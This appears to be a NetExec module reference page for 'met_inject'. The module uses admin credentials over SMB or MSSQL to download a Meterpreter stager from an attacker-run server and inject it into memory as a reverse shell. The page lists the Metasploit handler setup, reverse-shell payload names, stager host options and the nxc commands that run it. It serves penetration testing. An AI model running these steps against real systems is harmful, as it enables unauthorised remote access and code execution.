# `met_inject`

> Downloads the Meterpreter stager and injects it into memory

<p class="nxc-badges"><span class="nxc-badge nb-admin">Admin</span> <span class="nxc-badge nb-ph-execution">Execution</span> <span class="nxc-badge nb-cat">Privilege Escalation</span> <span class="nxc-badge nb-proto">smb</span> <span class="nxc-badge nb-proto">mssql</span></p>

| | |
|---|---|
| **Access tier** | You have admin-level access |
| **Phase** | :material-flash: Execution / shells |
| **Protocols** | `smb`, `mssql` |
| **Requires** | `admin-cred`, `metasploit-listener` |
| **Produces** | <span class="nxc-badge nb-prod-hot">shell</span> |

!!! warning "Extra prerequisite"

    On top of the access tier above, this needs **a Metasploit handler**.

!!! tip "When to use it"

    Gets a Meterpreter session without dropping a file to disk.

!!! danger "Opsec — loud"

    Downloads and injects a Meterpreter stager; high AV/EDR detection risk.

??? note "Module options (`-o KEY=value`)"

    ```text
    SRVHOST     IP hosting of the stager server
    SRVPORT     Stager port
    RAND        Random string given by metasploit (if using web_delivery)
    SSL         Stager server use https or http (default: https)

    This module is compatable with --obfs, --force-ps32 (PowerShell execution options)

    multi/handler method that don't require RAND:
        Set LHOST and LPORT (called SRVHOST and SRVPORT in nxc module options)
        Set payload to one of the following (non-exhaustive list):
            windows/x64/powershell_reverse_tcp
            windows/x64/powershell_reverse_tcp_ssl
    Web Delivery Method (exploit/multi/script/web_delivery):
        Set SRVHOST and SRVPORT
        Set target 2 (PSH)
        Set payload to what you want (windows/meterpreter/reverse_https, etc)
            check compatabile payloads with `show payloads`
        Optional: SET URIPATH {custom}
        After running, copy the end of the URL printed (e.g. M5LemwmDHV) and set RAND to that, or whatever you set URIPATH to
    ```

## Usage

=== "smb"

    ```bash
    nxc smb <target> -u <user> -p <pass> -M met_inject
    ```

=== "mssql"

    ```bash
    nxc mssql <target> -u <user> -p <pass> -M met_inject
    ```

## See also

[`smb` protocol](../protocols/smb.md) · [`mssql` protocol](../protocols/mssql.md) · [Methodology / kill-chain](../methodology/index.md)

---

<small>Source: `nxc/modules/met_inject.py` (76 lines)</small>
